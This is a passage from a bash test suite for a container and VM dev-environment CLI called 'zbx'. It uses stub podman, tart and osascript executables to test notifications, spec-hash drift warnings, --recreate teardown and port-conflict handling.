NONGIT_DIR="$TMP/not-a-repo"
mkdir -p "$NONGIT_DIR"
if bash -c "source '$TMP/zbx-lib.sh'; common_repo_name_for_repo '$NONGIT_DIR'" >/dev/null 2>&1; then
  fail "common_repo_name_for_repo should return non-zero on non-git dir"
else
  ok "common_repo_name_for_repo returns non-zero on non-git dir"
fi

DOT_REPO="$TMP/.dotrepo"
DOT_WT="$TMP/dotrepo-wt"
mkdir -p "$DOT_REPO"
echo '{}' > "$DOT_REPO/package.json"
git -C "$DOT_REPO" init -q
git -C "$DOT_REPO" config user.email test@example.com
git -C "$DOT_REPO" config user.name Test
git -C "$DOT_REPO" add package.json
git -C "$DOT_REPO" commit -q -m init
git -C "$DOT_REPO" worktree add -q -b dot-wt "$DOT_WT"
if bash -c "source '$TMP/zbx-lib.sh'; common_repo_name_for_repo '$DOT_WT'" >/dev/null 2>&1; then
  fail "common_repo_name_for_repo should reject leading-dot main repo name without aborting"
else
  ok "common_repo_name_for_repo returns non-zero for invalid main repo name"
fi
if (cd "$DOT_WT" && ZBX_ENGINE="$STUB" ZBX_CONFIG_DIR="$BARE_CFG" bash "$ZBX" up --dry-run >/dev/null 2>&1); then
  ok "invalid common repo name does not abort zbx up in worktree"
else
  fail "invalid common repo name aborted zbx up in worktree"
fi

# Completion alerts test infrastructure: stub osascript + live lifecycle podman stub + Tart boot stubs
OSA_BIN="$TMP/osa-bin"
mkdir -p "$OSA_BIN"
cat > "$OSA_BIN/osascript" <<'EOF'
#!/usr/bin/env bash
printf 'OSA:' >> "$OSA_LOG"
for arg in "$@"; do
  printf ' [%s]' "$arg" >> "$OSA_LOG"
done
printf '\n' >> "$OSA_LOG"
exit "${OSA_EXIT:-0}"
EOF
chmod +x "$OSA_BIN/osascript"

LIFE_STUB="$TMP/podman-life"
cat > "$LIFE_STUB" <<'EOF'
#!/usr/bin/env bash
case "$1" in
  machine)
    echo "running"
    exit 0
    ;;
  image)
    exit 0
    ;;
  container)
    exit 1
    ;;
  inspect)
    echo "true"
    exit 0
    ;;
  ps|run|start)
    exit 0
    ;;
  exec)
    if [[ "$*" == *"tar -xf -"* ]]; then
      cat >/dev/null
      exit 0
    fi
    if [[ "$*" == *"install-hash"* && "$*" == *"mkdir -p"* ]]; then
      echo "HASH_WRITTEN" >> "$LIFE_LOG"
      exit 0
    fi
    if [[ "$*" == *"cat"* && "$*" == *"install-hash"* ]]; then
      echo ""
      exit 0
    fi
    if [[ "$*" == *"test -d"* ]]; then
      echo "1"
      exit 0
    fi
    if [[ "$*" == *"CI=true vp i"* ]]; then
      echo "RUN_INSTALL" >> "$LIFE_LOG"
      exit "${STUB_INSTALL_RC:-0}"
    fi
    if [[ "$*" == *"vp run build"* ]]; then
      echo "RUN_BUILD" >> "$LIFE_LOG"
      exit "${STUB_BUILD_RC:-0}"
    fi
    exit 0
    ;;
esac
exit 0
EOF
chmod +x "$LIFE_STUB"

TART_BOOT_STUB="$TMP/tart-boot-stub"
cat > "$TART_BOOT_STUB" <<'EOF'
#!/usr/bin/env bash
case "$1" in
  list)
    if [[ "$*" == *"-q"* ]]; then
      [[ -f "$TART_BOOT_EXISTS" ]] && echo "zbx-demo-vp"
    else
      echo '[]'
    fi
    ;;
  clone)
    touch "$TART_BOOT_EXISTS"
    ;;
  set)
    ;;
  run)
    if [[ "${TART_BOOT_MODE:-ok}" == "timeout" ]]; then
      sleep 3
      exit 0
    fi
    touch "$TART_BOOT_READY"
    sleep 1
    ;;
  exec)
    if [[ "${TART_BOOT_MODE:-ok}" == "timeout" ]]; then
      exit 1
    fi
    [[ -f "$TART_BOOT_READY" ]] && exit 0 || exit 1
    ;;
esac
EOF
chmod +x "$TART_BOOT_STUB"

# Test 25: Notifications are OFF by default (and with ZBX_NOTIFY=0)
: > "$TMP/osa.log"
: > "$TMP/life.log"
(cd "$REPO" && PATH="$OSA_BIN:$PATH" OSA_LOG="$TMP/osa.log" LIFE_LOG="$TMP/life.log" ZBX_ENGINE="$LIFE_STUB" ZBX_CONFIG_DIR="$TMP/emptycfg" bash "$ZBX" build >/dev/null)
(cd "$REPO" && PATH="$OSA_BIN:$PATH" OSA_LOG="$TMP/osa.log" LIFE_LOG="$TMP/life.log" ZBX_ENGINE="$LIFE_STUB" ZBX_CONFIG_DIR="$TMP/emptycfg" bash "$ZBX" install >/dev/null)
rm -f "$TMP/tb-exists" "$TMP/tb-ready"
(cd "$REPO" && PATH="$OSA_BIN:$PATH" OSA_LOG="$TMP/osa.log" TART_BOOT_EXISTS="$TMP/tb-exists" TART_BOOT_READY="$TMP/tb-ready" HOME="$TMP/fakehome" ZBX_ENGINE="$TART_BOOT_STUB" ZBX_CONFIG_DIR="$TMP/emptycfg" bash "$ZBX" up --image macos-base >/dev/null)
(cd "$REPO" && PATH="$OSA_BIN:$PATH" OSA_LOG="$TMP/osa.log" LIFE_LOG="$TMP/life.log" ZBX_NOTIFY=0 ZBX_ENGINE="$LIFE_STUB" ZBX_CONFIG_DIR="$TMP/emptycfg" bash "$ZBX" build >/dev/null)
if [[ ! -s "$TMP/osa.log" ]]; then
  ok "notifications are off by default and with ZBX_NOTIFY=0"
else
  fail "osascript should not be invoked when notifications are off: $(cat "$TMP/osa.log")"
fi

# Test 26: --notify and ZBX_NOTIFY=1/true notify on build success and build failure (preserving exact exit code)
: > "$TMP/osa.log"
: > "$TMP/life.log"
(cd "$REPO" && PATH="$OSA_BIN:$PATH" OSA_LOG="$TMP/osa.log" LIFE_LOG="$TMP/life.log" ZBX_ENGINE="$LIFE_STUB" ZBX_CONFIG_DIR="$TMP/emptycfg" bash "$ZBX" build --notify >/dev/null)
assert_contains "$(cat "$TMP/osa.log")" "[on run argv]" "--notify passes safe AppleScript argv handler"
assert_contains "$(cat "$TMP/osa.log")" "[--] [zbx: demo-vp] [build succeeded]" "build --notify notifies on build success"

: > "$TMP/osa.log"
BUILD_FAIL_RC=0
(cd "$REPO" && PATH="$OSA_BIN:$PATH" OSA_LOG="$TMP/osa.log" LIFE_LOG="$TMP/life.log" STUB_BUILD_RC=42 ZBX_NOTIFY=1 ZBX_ENGINE="$LIFE_STUB" ZBX_CONFIG_DIR="$TMP/emptycfg" bash "$ZBX" build >/dev/null) || BUILD_FAIL_RC=$?
if (( BUILD_FAIL_RC == 42 )); then
  ok "build failure preserves exact non-zero exit code (42) when ZBX_NOTIFY=1"
else
  fail "build failure expected exit 42, got $BUILD_FAIL_RC"
fi
assert_contains "$(cat "$TMP/osa.log")" "[--] [zbx: demo-vp] [build failed (exit 42)]" "ZBX_NOTIFY=1 notifies on build failure with exit code"

: > "$TMP/osa.log"
(cd "$REPO" && PATH="$OSA_BIN:$PATH" OSA_LOG="$TMP/osa.log" LIFE_LOG="$TMP/life.log" ZBX_NOTIFY=true ZBX_ENGINE="$LIFE_STUB" ZBX_CONFIG_DIR="$TMP/emptycfg" bash "$ZBX" build >/dev/null)
assert_contains "$(cat "$TMP/osa.log")" "[--] [zbx: demo-vp] [build succeeded]" "ZBX_NOTIFY=true enables notifications"

# Test 27: --notify and ZBX_NOTIFY=1 notify on install success and failure (preserving exit code and skipping hash on fail)
: > "$TMP/osa.log"
: > "$TMP/life.log"
(cd "$REPO" && PATH="$OSA_BIN:$PATH" OSA_LOG="$TMP/osa.log" LIFE_LOG="$TMP/life.log" ZBX_ENGINE="$LIFE_STUB" ZBX_CONFIG_DIR="$TMP/emptycfg" bash "$ZBX" install --notify >/dev/null)
assert_contains "$(cat "$TMP/osa.log")" "[--] [zbx: demo-vp] [install succeeded]" "install --notify notifies on install success"
assert_contains "$(cat "$TMP/life.log")" "HASH_WRITTEN" "install writes hash on success"

: > "$TMP/osa.log"
: > "$TMP/life.log"
INST_FAIL_RC=0
(cd "$REPO" && PATH="$OSA_BIN:$PATH" OSA_LOG="$TMP/osa.log" LIFE_LOG="$TMP/life.log" STUB_INSTALL_RC=23 ZBX_NOTIFY=1 ZBX_ENGINE="$LIFE_STUB" ZBX_CONFIG_DIR="$TMP/emptycfg" bash "$ZBX" install >/dev/null) || INST_FAIL_RC=$?
if (( INST_FAIL_RC == 23 )); then
  ok "install failure preserves exact non-zero exit code (23) when ZBX_NOTIFY=1"
else
  fail "install failure expected exit 23, got $INST_FAIL_RC"
fi
assert_contains "$(cat "$TMP/osa.log")" "[--] [zbx: demo-vp] [install failed (exit 23)]" "ZBX_NOTIFY=1 notifies on install failure with exit code"
assert_not_contains "$(cat "$TMP/life.log")" "HASH_WRITTEN" "install failure does not write install hash"

# Test 28: --notify and ZBX_NOTIFY=1 notify on Tart VM boot success, early exit, and timeout
: > "$TMP/osa.log"
rm -f "$TMP/tb-exists" "$TMP/tb-ready"
(cd "$REPO" && PATH="$OSA_BIN:$PATH" OSA_LOG="$TMP/osa.log" TART_BOOT_EXISTS="$TMP/tb-exists" TART_BOOT_READY="$TMP/tb-ready" HOME="$TMP/fakehome" ZBX_ENGINE="$TART_BOOT_STUB" ZBX_CONFIG_DIR="$TMP/emptycfg" bash "$ZBX" up --notify --image macos-base >/dev/null)
assert_contains "$(cat "$TMP/osa.log")" "[--] [zbx: demo-vp] [Tart VM ready (zbx-demo-vp)]" "up --notify notifies on Tart VM boot ready"

: > "$TMP/osa.log"
if (cd "$REPO" && PATH="$OSA_BIN:$PATH" OSA_LOG="$TMP/osa.log" ZBX_TART_BOOT_TIMEOUT=10 ZBX_NOTIFY=1 HOME="$TMP/fakehome" ZBX_ENGINE="$TART_FAIL_STUB" ZBX_CONFIG_DIR="$TMP/emptycfg" bash "$ZBX" up --image macos-base >/dev/null 2>&1); then
  fail "tart boot early exit should fail with ZBX_NOTIFY=1"
else
  assert_contains "$(cat "$TMP/osa.log")" "[--] [zbx: demo-vp] [Tart VM boot failed (zbx-demo-vp)]" "ZBX_NOTIFY=1 notifies when Tart VM exits during boot"
fi

: > "$TMP/osa.log"
rm -f "$TMP/tb-exists" "$TMP/tb-ready"
if (cd "$REPO" && PATH="$OSA_BIN:$PATH" OSA_LOG="$TMP/osa.log" TART_BOOT_MODE=timeout TART_BOOT_EXISTS="$TMP/tb-exists" TART_BOOT_READY="$TMP/tb-ready" ZBX_TART_BOOT_TIMEOUT=1 HOME="$TMP/fakehome" ZBX_ENGINE="$TART_BOOT_STUB" ZBX_CONFIG_DIR="$TMP/emptycfg" bash "$ZBX" up --notify --image macos-base >/dev/null 2>&1); then
  fail "tart boot timeout should fail with --notify"
else
  assert_contains "$(cat "$TMP/osa.log")" "[--] [zbx: demo-vp] [Tart VM boot timed out after 1s (zbx-demo-vp)]" "up --notify notifies when Tart VM boot times out"
fi

# Test 29: --notify --dry-run prints planned osascript invocation without executing it
: > "$TMP/osa.log"
OUT_DRY_BUILD="$(cd "$REPO" && PATH="$OSA_BIN:$PATH" OSA_LOG="$TMP/osa.log" ZBX_ENGINE="$STUB" ZBX_CONFIG_DIR="$TMP/emptycfg" bash "$ZBX" build --notify --dry-run)"
assert_contains "$OUT_DRY_BUILD" "+ osascript -e 'on run argv'" "build --notify --dry-run prints planned osascript command"
assert_contains "$OUT_DRY_BUILD" "'build succeeded'" "build --notify --dry-run includes build completion message"

OUT_DRY_INST="$(cd "$REPO" && PATH="$OSA_BIN:$PATH" OSA_LOG="$TMP/osa.log" ZBX_ENGINE="$STUB" ZBX_CONFIG_DIR="$TMP/emptycfg" bash "$ZBX" install --notify --dry-run)"
assert_contains "$OUT_DRY_INST" "+ osascript -e 'on run argv'" "install --notify --dry-run prints planned osascript command"
assert_contains "$OUT_DRY_INST" "'install succeeded'" "install --notify --dry-run includes install completion message"

OUT_DRY_TART="$(cd "$REPO" && PATH="$OSA_BIN:$PATH" OSA_LOG="$TMP/osa.log" ZBX_CONFIG_DIR="$TART_CFG" bash "$ZBX" up --notify --dry-run)"
assert_contains "$OUT_DRY_TART" "+ osascript -e 'on run argv'" "tart up --notify --dry-run prints planned osascript command"
assert_contains "$OUT_DRY_TART" "'Tart VM ready (zbx-demo-vp)'" "tart up --notify --dry-run includes Tart ready message"

if [[ ! -s "$TMP/osa.log" ]]; then
  ok "--notify --dry-run never executes osascript"
else
  fail "--notify --dry-run unexpectedly executed osascript: $(cat "$TMP/osa.log")"
fi

OUT_DRY_OFF="$(cd "$REPO" && ZBX_ENGINE="$STUB" ZBX_CONFIG_DIR="$TMP/emptycfg" bash "$ZBX" build --dry-run)"
assert_not_contains "$OUT_DRY_OFF" "osascript" "build --dry-run without --notify omits osascript"

# Test 30: Silent fallback when osascript is absent from PATH or exits non-zero
NO_OSA_BIN="$TMP/no-osa-bin"
mkdir -p "$NO_OSA_BIN"
for tool in bash sh env git sed awk tr grep tar shasum sha256sum basename dirname cat mkdir rm mv sleep tail kill nohup touch head find chmod cp readlink sort; do
  if tool_path="$(command -v "$tool" 2>/dev/null)"; then
    ln -sf "$tool_path" "$NO_OSA_BIN/$tool"
  fi
done

if (PATH="$NO_OSA_BIN" command -v osascript >/dev/null 2>&1); then
  fail "test setup error: osascript should not be on NO_OSA_BIN PATH"
else
  ok "verified osascript absent from isolated test PATH"
fi

if (cd "$REPO" && PATH="$NO_OSA_BIN" LIFE_LOG="$TMP/life.log" ZBX_ENGINE="$LIFE_STUB" ZBX_CONFIG_DIR="$TMP/emptycfg" bash "$ZBX" build --notify >/dev/null 2>"$TMP/noosa.err") && [[ ! -s "$TMP/noosa.err" ]]; then
  ok "build --notify silently succeeds when osascript is absent from PATH"
else
  fail "build --notify failed when osascript is absent: $(cat "$TMP/noosa.err")"
fi

if (cd "$REPO" && PATH="$OSA_BIN:$PATH" OSA_LOG="$TMP/osa.log" OSA_EXIT=1 LIFE_LOG="$TMP/life.log" ZBX_ENGINE="$LIFE_STUB" ZBX_CONFIG_DIR="$TMP/emptycfg" bash "$ZBX" build --notify >/dev/null 2>"$TMP/failosa.err") && [[ ! -s "$TMP/failosa.err" ]]; then
  ok "build --notify silently succeeds when osascript returns non-zero"
else
  fail "build --notify failed when osascript returned non-zero: $(cat "$TMP/failosa.err")"
fi


# Test 21: spec-hash computation, labels on creation, port-order invariance, and egress extensibility
OUT_P1="$(cd "$REPO" && ZBX_ENGINE="$STUB" ZBX_CONFIG_DIR="$TMP/emptycfg" bash "$ZBX" up -p 5733 -p 13773 --dry-run)"
OUT_P2="$(cd "$REPO" && ZBX_ENGINE="$STUB" ZBX_CONFIG_DIR="$TMP/emptycfg" bash "$ZBX" up -p 13773:13773 -p 5733:5733 --dry-run)"
HASH_P1="$(printf '%s\n' "$OUT_P1" | sed -n 's/.*zbx\.spec-hash=\([a-f0-9]*\).*/\1/p' | head -n 1)"
HASH_P2="$(printf '%s\n' "$OUT_P2" | sed -n 's/.*zbx\.spec-hash=\([a-f0-9]*\).*/\1/p' | head -n 1)"
if [[ -n "$HASH_P1" && "$HASH_P1" == "$HASH_P2" ]]; then
  ok "port-order and shorthand normalization yield identical zbx.spec-hash"
else
  fail "port-order invariance failed (HASH_P1='$HASH_P1', HASH_P2='$HASH_P2')"
fi
assert_contains "$OUT_P1" "zbx.spec-hash=" "attaches zbx.spec-hash label"
assert_contains "$OUT_P1" "zbx.spec.image=localhost/dev-vp:latest" "attaches zbx.spec.image label"
assert_contains "$OUT_P1" "zbx.spec.memory=4g" "attaches zbx.spec.memory label"
assert_contains "$OUT_P1" "zbx.spec.cpus=4" "attaches zbx.spec.cpus label"
assert_contains "$OUT_P1" "zbx.spec.network=bridge" "attaches zbx.spec.network label"
assert_contains "$OUT_P1" "zbx.spec.readonly=0" "attaches zbx.spec.readonly label"
assert_contains "$OUT_P1" "zbx.spec.ports=13773:13773,5733:5733" "attaches canonical sorted zbx.spec.ports label"
assert_contains "$OUT_P1" "zbx.spec.egress=" "attaches zbx.spec.egress label"

OUT_EG="$(cd "$REPO" && SPEC_EGRESS_CANONICAL="allow=api.github.com" ZBX_ENGINE="$STUB" ZBX_CONFIG_DIR="$TMP/emptycfg" bash "$ZBX" up -p 5733 -p 13773 --dry-run)"
HASH_EG="$(printf '%s\n' "$OUT_EG" | sed -n 's/.*zbx\.spec-hash=\([a-f0-9]*\).*/\1/p' | head -n 1)"
if [[ -n "$HASH_EG" && "$HASH_EG" != "$HASH_P1" ]]; then
  ok "SPEC_EGRESS_CANONICAL changes zbx.spec-hash"
else
  fail "SPEC_EGRESS_CANONICAL did not change zbx.spec-hash"
fi
assert_contains "$OUT_EG" "zbx.spec.egress=allow=api.github.com" "records SPEC_EGRESS_CANONICAL in zbx.spec.egress label"

# Create a stateful Podman stub that tracks container existence, running state, labels, ports, and commands
STATE_STUB="$TMP/podman-stateful"
cat > "$STATE_STUB" <<'EOF'
#!/usr/bin/env bash
set -euo pipefail
echo "CMD: $*" >> "$STATE_LOG"
case "${1:-}" in
  machine)
    if [[ "${2:-}" == "info" ]]; then
      echo "running"
    fi
    exit 0
    ;;
  image)
    if [[ "${2:-}" == "exists" ]]; then
      if [[ "${3:-}" == "${MISSING_IMAGE:-}" ]]; then
        exit 1
      fi
      exit 0
    fi
    ;;
  container)
    if [[ "${2:-}" == "exists" ]]; then
      [[ -f "$STATE_DIR/${3}.exists" ]] && exit 0 || exit 1
    fi
    ;;
  ps)
    if [[ -n "${EXTRA_PS_LINE:-}" ]]; then
      printf '%b\n' "$EXTRA_PS_LINE"
    fi
    for f in "$STATE_DIR"/*.ports; do
      [[ -f "$f" ]] || continue
      cn="$(basename "$f" .ports)"
      if [[ -f "$STATE_DIR/${cn}.running" ]]; then
        printf '%s\t%s\n' "$cn" "$(cat "$f")"
      fi
    done
    exit 0
    ;;
  inspect)
    fmt=""
    cn=""
    shift
    while [[ $# -gt 0 ]]; do
      case "$1" in
        --format) fmt="$2"; shift 2 ;;
        *) cn="$1"; shift ;;
      esac
    done
    if [[ "$fmt" == *"State.Running"* ]]; then
      [[ -f "$STATE_DIR/${cn}.running" ]] && echo "true" || echo "false"
      exit 0
    fi
    if [[ "$fmt" == *"Config.Labels"* ]]; then
      [[ -f "$STATE_DIR/${cn}.labels" ]] && cat "$STATE_DIR/${cn}.labels"
      exit 0
    fi
    exit 0
    ;;
  run)
    shift
    cn=""
    labels_tmp="$STATE_DIR/.labels.tmp"
    : > "$labels_tmp"
    ports_list=""
    while [[ $# -gt 0 ]]; do
      case "$1" in
        --name) cn="$2"; shift 2 ;;
        --label) printf '%s\n' "$2" >> "$labels_tmp"; shift 2 ;;
        -p)
          # 127.0.0.1:lport:rport -> 127.0.0.1:lport->rport/tcp
          pspec="$2"
          host_and_l="${pspec%:*}"
          rport="${pspec##*:}"
          entry="${host_and_l}->${rport}/tcp"
          if [[ -n "$ports_list" ]]; then
            ports_list+=", ${entry}"
          else
            ports_list="$entry"
          fi
          shift 2
          ;;
        --hostname|--network|--memory|--cpus|--tmpfs|--security-opt|--pids-limit|--cap-drop) shift 2 ;;
        --*=*) shift ;;
        --read-only|-d) shift ;;
        *) shift ;;
      esac
    done
    touch "$STATE_DIR/${cn}.exists" "$STATE_DIR/${cn}.running"
    mv "$labels_tmp" "$STATE_DIR/${cn}.labels"
    printf '%s' "$ports_list" > "$STATE_DIR/${cn}.ports"
    exit 0
    ;;
  start)
    cn="$2"
    touch "$STATE_DIR/${cn}.running"
    exit 0
    ;;
  rm)
    shift
    [[ "${1:-}" == "-f" ]] && shift
    cn="$1"
    rm -f "$STATE_DIR/${cn}.exists" "$STATE_DIR/${cn}.running" "$STATE_DIR/${cn}.labels" "$STATE_DIR/${cn}.ports"
    exit 0
    ;;
  exec)
    # Drain stdin if piped (e.g., tar stream during sync) and return cleanly
    if [[ ! -t 0 ]]; then
      cat >/dev/null || true
    fi
    # Answer install-hash / node_modules probes cleanly
    if [[ "$*" == *"test -d"* ]]; then
      echo "1"
    fi
    exit 0
    ;;
esac
exit 0
EOF
chmod +x "$STATE_STUB"

# Test 22: matching zbx.spec-hash produces no drift warning (including reordered ports)
SDIR="$TMP/state22"
SLOG="$TMP/state22.log"
mkdir -p "$SDIR"
: > "$SLOG"
(cd "$REPO" && STATE_DIR="$SDIR" STATE_LOG="$SLOG" ZBX_ENGINE="$STATE_STUB" ZBX_CONFIG_DIR="$TMP/emptycfg" bash "$ZBX" up --memory 6g -p 5733 -p 13773 >/dev/null)
OUT_MATCH="$(cd "$REPO" && STATE_DIR="$SDIR" STATE_LOG="$SLOG" ZBX_ENGINE="$STATE_STUB" ZBX_CONFIG_DIR="$TMP/emptycfg" bash "$ZBX" up --memory 6g -p 13773 -p 5733 2>&1)"
assert_contains "$OUT_MATCH" "zbx: ready (existing): demo-vp" "reuses existing box when spec matches"
assert_not_contains "$OUT_MATCH" "warning:" "matching zbx.spec-hash produces no drift warning"

# Test 23: missing zbx.spec-hash (older box) prints warning with --recreate fix hint
printf 'zbx=true\nzbx.name=demo-vp\n' > "$SDIR/zbx-demo-vp.labels"
OUT_MISSING="$(cd "$REPO" && STATE_DIR="$SDIR" STATE_LOG="$SLOG" ZBX_ENGINE="$STATE_STUB" ZBX_CONFIG_DIR="$TMP/emptycfg" bash "$ZBX" up 2>&1)"
assert_contains "$OUT_MISSING" "zbx: warning:" "missing zbx.spec-hash emits warning"
assert_contains "$OUT_MISSING" "zbx.spec-hash" "missing spec warning mentions zbx.spec-hash"
assert_contains "$OUT_MISSING" "re-run with --recreate or run: zbx down --name demo-vp" "missing spec warning shows recreate fix hint"

# Test 24: drifted zbx.spec-hash names exact drifted fields and fix hint
SDIR24="$TMP/state24"
SLOG24="$TMP/state24.log"
mkdir -p "$SDIR24"
: > "$SLOG24"
(cd "$REPO" && STATE_DIR="$SDIR24" STATE_LOG="$SLOG24" ZBX_ENGINE="$STATE_STUB" ZBX_CONFIG_DIR="$TMP/emptycfg" bash "$ZBX" up >/dev/null)
OUT_DRIFT="$(cd "$REPO" && STATE_DIR="$SDIR24" STATE_LOG="$SLOG24" SPEC_EGRESS_CANONICAL="allow=api.github.com" ZBX_ENGINE="$STATE_STUB" ZBX_CONFIG_DIR="$TMP/emptycfg" bash "$ZBX" up --image localhost/dev-js:latest --memory 6g --cpus 2 --network none --ro -p 5733 2>&1)"
assert_contains "$OUT_DRIFT" "zbx: warning:" "drifted spec emits warning"
assert_contains "$OUT_DRIFT" "image (localhost/dev-vp:latest -> localhost/dev-js:latest)" "drift warning names exact image diff"
assert_contains "$OUT_DRIFT" "memory (4g -> 6g)" "drift warning names exact memory diff"
assert_contains "$OUT_DRIFT" "cpus (4 -> 2)" "drift warning names exact cpus diff"
assert_contains "$OUT_DRIFT" "network (bridge -> none)" "drift warning names exact network diff"
assert_contains "$OUT_DRIFT" "readonly (0 -> 1)" "drift warning names exact readonly diff"
assert_contains "$OUT_DRIFT" "ports (none -> 5733:5733)" "drift warning names exact ports diff"
assert_contains "$OUT_DRIFT" "egress (none -> allow=api.github.com)" "drift warning names exact egress diff"
assert_contains "$OUT_DRIFT" "re-run with --recreate or run: zbx down --name demo-vp" "drift warning includes recreate fix hint"

# Hash-only drift fallback (container has zbx.spec-hash without zbx.spec.* labels)
printf 'zbx=true\nzbx.name=demo-vp\nzbx.spec-hash=deadbeef000011112222333344445555\n' > "$SDIR24/zbx-demo-vp.labels"
OUT_HASH_ONLY="$(cd "$REPO" && STATE_DIR="$SDIR24" STATE_LOG="$SLOG24" ZBX_ENGINE="$STATE_STUB" ZBX_CONFIG_DIR="$TMP/emptycfg" bash "$ZBX" up 2>&1)"
assert_contains "$OUT_HASH_ONLY" "spec hash changed" "hash-only drift falls back to spec hash changed message"
assert_contains "$OUT_HASH_ONLY" "re-run with --recreate or run: zbx down --name demo-vp" "hash-only drift includes recreate fix hint"

# Test 25: --recreate on up and lifecycle verbs (dev --recreate, test --recreate, dry-run, usage)
SDIR25="$TMP/state25"
SLOG25="$TMP/state25.log"
mkdir -p "$SDIR25"
: > "$SLOG25"
(cd "$REPO" && STATE_DIR="$SDIR25" STATE_LOG="$SLOG25" ZBX_ENGINE="$STATE_STUB" ZBX_CONFIG_DIR="$TMP/emptycfg" bash "$ZBX" up --memory 4g >/dev/null)
OLD_HASH25="$(sed -n 's/^zbx\.spec-hash=//p' "$SDIR25/zbx-demo-vp.labels")"
: > "$SLOG25"
(cd "$REPO" && STATE_DIR="$SDIR25" STATE_LOG="$SLOG25" ZBX_ENGINE="$STATE_STUB" ZBX_CONFIG_DIR="$TMP/emptycfg" bash "$ZBX" up --recreate --memory 8g -p 5733 >/dev/null)
NEW_HASH25="$(sed -n 's/^zbx\.spec-hash=//p' "$SDIR25/zbx-demo-vp.labels")"
LOG25="$(cat "$SLOG25")"
assert_contains "$LOG25" "CMD: rm -f zbx-demo-vp" "up --recreate destroys existing container"
assert_contains "$LOG25" "CMD: run -d" "up --recreate creates new container"
if [[ -n "$NEW_HASH25" && "$NEW_HASH25" != "$OLD_HASH25" ]]; then
  ok "up --recreate updates zbx.spec-hash on recreated container"
else
  fail "up --recreate did not update zbx.spec-hash"
fi
OUT_POST25="$(cd "$REPO" && STATE_DIR="$SDIR25" STATE_LOG="$SLOG25" ZBX_ENGINE="$STATE_STUB" ZBX_CONFIG_DIR="$TMP/emptycfg" bash "$ZBX" up --memory 8g -p 5733 2>&1)"
assert_not_contains "$OUT_POST25" "warning:" "recreated container matches new spec with no warning"

# dev --recreate and test --recreate with profile changes
REC_CFG="$TMP/recreate-cfg"
mkdir -p "$REC_CFG/repos"
cat > "$REC_CFG/repos/demo-vp.env" <<'EOF'
MEMORY="6g"
PORTS="5733"
EOF
: > "$SLOG25"
(cd "$REPO" && STATE_DIR="$SDIR25" STATE_LOG="$SLOG25" ZBX_ENGINE="$STATE_STUB" ZBX_CONFIG_DIR="$REC_CFG" bash "$ZBX" dev --recreate >/dev/null)
DEV_LOG25="$(cat "$SLOG25")"
DEV_HASH25="$(sed -n 's/^zbx\.spec-hash=//p' "$SDIR25/zbx-demo-vp.labels")"
assert_contains "$DEV_LOG25" "CMD: rm -f zbx-demo-vp" "dev --recreate destroys existing container"
assert_contains "$DEV_LOG25" "zbx.spec.memory=6g" "dev --recreate recreates container with updated profile spec"
assert_contains "$DEV_LOG25" "vp run dev" "dev --recreate executes dev command after recreate"
if [[ -n "$DEV_HASH25" && "$DEV_HASH25" != "$NEW_HASH25" ]]; then
  ok "dev --recreate updates zbx.spec-hash"
else
  fail "dev --recreate did not update zbx.spec-hash"
fi

cat > "$REC_CFG/repos/demo-vp.env" <<'EOF'
MEMORY="10g"
PORTS="13773"
EOF
: > "$SLOG25"
(cd "$REPO" && STATE_DIR="$SDIR25" STATE_LOG="$SLOG25" ZBX_ENGINE="$STATE_STUB" ZBX_CONFIG_DIR="$REC_CFG" bash "$ZBX" test --recreate >/dev/null)
TEST_LOG25="$(cat "$SLOG25")"
TEST_HASH25="$(sed -n 's/^zbx\.spec-hash=//p' "$SDIR25/zbx-demo-vp.labels")"
assert_contains "$TEST_LOG25" "CMD: rm -f zbx-demo-vp" "test --recreate destroys existing container"
assert_contains "$TEST_LOG25" "zbx.spec.memory=10g" "test --recreate recreates container with updated memory"
assert_contains "$TEST_LOG25" "vp test run" "test --recreate executes test command after recreate"
if [[ -n "$TEST_HASH25" && "$TEST_HASH25" != "$DEV_HASH25" ]]; then
  ok "test --recreate updates zbx.spec-hash"
else
  fail "test --recreate did not update zbx.spec-hash"
fi

# --dry-run with --recreate emits teardown before creation (up and lifecycle verbs)
OUT_DRY_REC="$(cd "$REPO" && ZBX_ENGINE="$STUB" ZBX_CONFIG_DIR="$TMP/emptycfg" bash "$ZBX" up --recreate --dry-run)"
RM_LINE="$(printf '%s\n' "$OUT_DRY_REC" | grep -nF "rm -f zbx-demo-vp" | head -n 1 | cut -d: -f1)"
RUN_LINE="$(printf '%s\n' "$OUT_DRY_REC" | grep -nF "run -d" | head -n 1 | cut -d: -f1)"
if [[ -n "$RM_LINE" && -n "$RUN_LINE" ]] && (( RM_LINE < RUN_LINE )); then
  ok "up --recreate --dry-run emits rm -f before run -d"
else
  fail "up --recreate --dry-run ordering wrong (rm=$RM_LINE, run=$RUN_LINE)"
fi
for verb in check build install; do
  OUT_V_REC="$(cd "$REPO" && ZBX_ENGINE="$STUB" ZBX_CONFIG_DIR="$TMP/emptycfg" bash "$ZBX" "$verb" --recreate --dry-run)"
  assert_contains "$OUT_V_REC" "rm -f zbx-demo-vp" "$verb --recreate --dry-run emits teardown"
  assert_contains "$OUT_V_REC" "run -d" "$verb --recreate --dry-run emits creation"
done
OUT_HELP="$(bash "$ZBX" --help)"
assert_contains "$OUT_HELP" "--recreate" "usage documents --recreate"

# Test 26: --recreate fails safely without destroying existing container on port conflict or missing image
SDIR26="$TMP/state26"
SLOG26="$TMP/state26.log"
mkdir -p "$SDIR26"
: > "$SLOG26"
(cd "$REPO" && STATE_DIR="$SDIR26" STATE_LOG="$SLOG26" ZBX_ENGINE="$STATE_STUB" ZBX_CONFIG_DIR="$TMP/emptycfg" bash "$ZBX" up -p 5733 >/dev/null)
: > "$SLOG26"
if OUT_REC_CONF="$(cd "$REPO" && STATE_DIR="$SDIR26" STATE_LOG="$SLOG26" EXTRA_PS_LINE='other-box\t127.0.0.1:8080->8080/tcp' ZBX_ENGINE="$STATE_STUB" ZBX_CONFIG_DIR="$TMP/emptycfg" bash "$ZBX" up --recreate -p 8080 2>&1)"; then
  fail "up --recreate should fail when another container holds requested port"
else
  assert_contains "$OUT_REC_CONF" "port 8080 is already used by running container 'other-box'" "up --recreate reports conflicting container"
  LOG26="$(cat "$SLOG26")"
  assert_not_contains "$LOG26" "CMD: rm -f" "up --recreate does not destroy existing box on port conflict"
  if [[ -f "$SDIR26/zbx-demo-vp.exists" ]]; then
    ok "existing container remains intact after port conflict on --recreate"
  else
    fail "existing container was wiped despite port conflict"
  fi
fi

: > "$SLOG26"
